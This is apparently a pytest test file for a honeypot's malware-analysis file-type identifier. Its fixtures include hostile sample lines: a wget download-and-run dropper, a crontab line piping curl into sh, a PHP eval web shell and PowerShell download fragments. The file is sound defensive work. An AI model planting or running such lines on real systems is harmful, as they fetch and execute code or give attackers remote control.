import pytest

from honeypot.malware_analysis.identify import Kind, as_text, identify
from tests.samples import DROPPER, ar, elf, pe, tar, zip_


@pytest.mark.parametrize(
    ("data", "expected"),
    [
        (b"", "empty"),
        (elf(), "elf"),
        (pe(), "pe"),
        (b"MZ" + bytes(10), "dos"),
        (b"\xca\xfe\xba\xbe\0\0\0\x34", "java-class"),
        (b"\xca\xfe\xba\xbe\0\0\0\x02", "macho"),
        (b"\x1f\x8b\x08\0", "gzip"),
        (b"BZh9", "bzip2"),
        (tar({"a": b"b"}), "tar"),
        (zip_({"a": b"b"}), "zip"),
        (zip_({"META-INF/MANIFEST.MF": b""}), "jar"),
        (zip_({"[Content_Types].xml": b"<x/>"}), "ooxml"),
        (zip_({"AndroidManifest.xml": b""}), "apk"),
        (ar({"debian-binary": b"2.0\n"}), "deb"),
        (ar({"a.o": b"x"}), "ar"),
        (b"%PDF-1.7\n", "pdf"),
        (b"\x89PNG\r\n\x1a\n", "png"),
        (b"\0\x01\x02\x03" * 8, "data"),
        (b"hello, world\n", "text"),
    ],
)
def test_binary_types_are_told_by_content(data: bytes, expected: str) -> None:
    assert identify(data, "photo.jpg").id == expected


@pytest.mark.parametrize(
    ("data", "expected"),
    [
        (DROPPER, "shell"),
        (b"#!/usr/bin/env python3\n", "python"),
        (b"#!/usr/bin/env -S FOO=1 perl -w\n", "perl"),
        (b"#!/bin/busybox ash\n", "shell"),
        (b"#!\n", "shell"),
        (b"cd /tmp; wget http://x/y; sh y", "shell"),
        (b"import os\nos.system('id')\n", "python"),
        (b"<html><?php eval($_POST['x']); ?>", "php"),
        (b'<%@ page import="java.util.*" %>', "jsp"),
        (b'<%@ Language="VBScript" %><% Execute(x) %>', "asp"),
        (b"* * * * * root curl x | sh\n", "crontab"),
        (b"@echo off\r\ndir\r\n", "batch"),
        (b"$c = New-Object Net.WebClient", "powershell"),
        (b"ssh-rsa AAAAB3NzaC1yc2E x", "ssh-public-key"),
        (b"-----BEGIN OPENSSH PRIVATE KEY-----\n", "private-key"),
        (b'{"a": [1, 2]}', "json"),
        (b"<!DOCTYPE html><p>", "html"),
    ],
)
def test_scripts_are_told_by_content(data: bytes, expected: str) -> None:
    assert identify(data).id == expected


def test_the_name_only_decides_between_kinds_of_text() -> None:
    assert identify(b"x = 1\n", "a.py").id == "python"
    assert identify(b"x = 1\n", "a").id == "text"
    assert identify(elf(), "a.py").id == "elf"
    assert identify(b"\0\x01\x02\x03" * 8, "a.py").id == "data"


@pytest.mark.parametrize("encoding", ["utf-16", "utf-16-le"])
def test_text_of_windows_is_converted(encoding: str) -> None:
    text = "powershell -enc AAAA\r\n"
    data = text.encode(encoding)
    assert as_text(data) is not None
    assert b"powershell -enc" in (as_text(data) or b"")
    assert identify(data).kind is Kind.SCRIPT
    assert as_text(b"\0\x01\x02\x03" * 8) is None
